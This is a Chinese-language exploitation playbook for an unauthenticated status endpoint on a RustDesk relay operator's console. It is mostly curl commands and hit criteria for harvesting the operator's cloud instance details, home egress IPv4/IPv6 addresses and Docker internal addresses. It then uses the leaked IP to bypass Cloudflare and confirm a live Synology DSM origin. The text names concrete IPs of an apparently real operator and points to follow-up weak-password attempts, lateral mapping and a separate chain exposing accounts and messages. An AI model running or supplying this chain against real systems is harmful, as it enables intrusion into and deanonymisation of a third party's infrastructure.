# RustDesk 中转控制台 GET /api/relay/status 零鉴权 → 云实例/出口 IP/内网拓扑泄露 + DSM 源站定位

## 0. 适用与前置

- 目标形态：RustDesk 中转（hbbr/relay）运营方的自研控制台，主域常见 `/admin` 403、`/login` 200，前端 Vite/SPA，后端 Express 挂在 `/api`，Cloudflare 前置。
- 零账号、零 Cookie、零 Token，只需 HTTPS 可达。
- **必须直连**：`curl --noproxy '*'`（本机/平台 mitm 代理会改写响应，出现 502/000/TLS EOF 一律先怀疑信道）。
- **先立 SPA 假阳性基线**：Express + Vite 会把任何不存在的 `/api` 路径兜底成首页并返回 `200 + text/html + 几百字节`，所以"200"本身不算命中。

## 1. 步骤 0 —— 假阳性基线（必做）

```bash
H='https://<relay-console>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k -A "$UA")

"${C[@]}" -o base.bin -w 'base http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/artex_no_such_$(date +%s)"
sha256sum base.bin
```

判据：`200 + text/html + 数百字节`（实测基线 849B 量级）= SPA 回落负样本。记住 size/sha，之后同形同大小的 200 一律丢弃。

## 2. 步骤 1 —— 主判据：GET /api/relay/status

```bash
"${C[@]}" -D relay.hdr -o relay.json \
  -w 'relay http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/relay/status"
head -1 relay.hdr
jq '{now, cloud, relay, n:(.switchLog|length), first:.switchLog[0]}' relay.json
```

命中判据（三条同时成立）：

1. `200` + `Content-Type: application/json; charset=utf-8`（**不是** 849B 的 HTML 兜底）；
2. 体积在 10^5 字节量级（本次 133,391B）；
3. JSON 顶层出现 `cloud` / `relay` / `switchLog` 三段结构。

泄露字段清单（本次实测样板，换目标值会变、结构通常不变）：

| 段 | 字段 | 情报含义 |
|---|---|---|
| `cloud` | `publicIp`、`zone`、`name`、`state`、`cpu`、`memoryGb`、`bandwidthMbps`、`expiredTime` | 云实例坐标/规格/带宽/到期时间（本次 publicIp=43.132.190.239，zone=ap-hongkong-2，20Mbps，到期 2026-11-20） |
| `relay` | `uptime_s`、`disk_used_pct`、`hbbr_active` | 宿主运行态（本次 uptime≈53 天、磁盘 19.4%、hbbr 在跑） |
| `switchLog[]` | `ts`、`enabled`、`from`、`via` | 运营者出口 IP/家宽 IPv6 + Docker 内网转发地址（本次 from=138.19.124.158、5 个 240e:3b2: IPv6、via=172.19.0.2） |
| 其余 | 1440 点流量历史、900 点三网线路质量 | 业务规模与线路拓扑 |

## 3. 步骤 2 —— 情报转资产：publicIp 当该运营方其他子域的源站候选

Cloudflare 前置下，控制面自己吐出来的 `publicIp` 往往就是同运营方其他子域的真实源站。逐个候选子域做三对照（TLS 证书 CN/SAN、Host 头直连、页面标题）：

```bash
IP='<cloud.publicIp>'
SUB='mac.<主域>'          # 任意同运营方子域候选
"${C[@]}" -D dsm.hdr -o dsm.html -w 'dsm http=%{http_code} size=%{size_download}\n' \
  --resolve "$SUB:443:$IP" "https://$SUB/"
grep -o '<title>[^<]*</title>' dsm.html
```

判据：`200` + `<title>... Synology DiskStation</title>`（本次 200 / 11,702B）。说明该 publicIp 即该子域真实源站，已绕过 Cloudflare 直连。

## 4. 步骤 3 —— 确权是活体 DSM，而非证书/标题巧合

```bash
"${C[@]}" --resolve "$SUB:443:$IP" \
  "https://$SUB/webapi/query.cgi?api=SYNO.API.Info&version=1&method=query&query=SYNO.API.Auth,SYNO.Core.Desktop.SessionData"
```

判据：`200` + `{"data":{"SYNO.API.Auth":{"maxVersion":7,"minVersion":1,"path":"entry.cgi"},"SYNO.Core.Desktop.SessionData":{...}},"success":true}`（本次 198B）——DSM 7.x、Auth v7 可交互，关联成立。

## 5. 判定链（缺一不可）

1. 基线是 HTML 兜底、`/api/relay/status` 是 JSON ⇒ 命中真实后端路由，不是 SPA 伪 200；
2. 请求未带任何 Cookie/Authorization/Token ⇒ 零鉴权成立；
3. `publicIp` + 子域 Host 直连得到 DSM 登录页 ⇒ 同主机、源站绕行成立；
4. `SYNO.API.Info` 返回 Auth v7 ⇒ 活体应用确权，排除仅证书/标题巧合。

## 6. 失败时的常见原因

- **所有路径都 200 + text/html + 与 base 同大小**：全是 SPA 兜底，后端不在该 vhost。换 Host/SNI、从 `/admin`、`/login` 页面 JS 里找真实 API base，或 `--resolve` 钉源站。
- **`/api/relay/status` 404**：该版本无此路由或前缀不同（试 `/api/v1/relay/status`）；先用 `/api/health` 判断 Express 后端是否挂在 `/api`。
- **403 / Cloudflare 1020 / 521**：出口被风控或源站不可达，换出口重试，不要判成"有鉴权"。
- **200 JSON 但 `cloud` 为空**：实例未托管在云 API（自建机房），此时 `relay`/`switchLog` 情报仍然有效，别整条判负。
- **直连 publicIp 超时/拒绝**：该 IP 可能只对 CDN 回源白名单开放 443；换 80/8443 等端口或换候选子域，不代表关联不成立。
- **走代理出现 502/000/TLS EOF**：典型信道假阴性，必须 `--noproxy '*'`。

## 7. 影响与后续用法

- 危害面：基础设施与运营者网络身份泄露——云厂商实例坐标/规格/到期时间、relay 宿主运行态、运营者出口 IP 与 IPv6、Docker 内网地址；同时给出 Cloudflare 绕行直连源站的线索，可用于后续后台/弱口令靶点筛选与横向测绘。
- 本次响应内**未见 token/密钥类凭据**，按要求定级 `info-expose/medium`，不要夸大成凭据泄露。
- 与本平台 `/api/*` 业务数据面零鉴权（accounts/messages/contacts/dossier/media）是**两条独立利用链**：本条只取基础设施情报，不涉及 PII 面。
- 复现红线：只读 GET；串行 ≥3s，不并发；不做口令尝试（弱凭据验证另按 ≤50 次/入口、≤5 分钟预算执行）。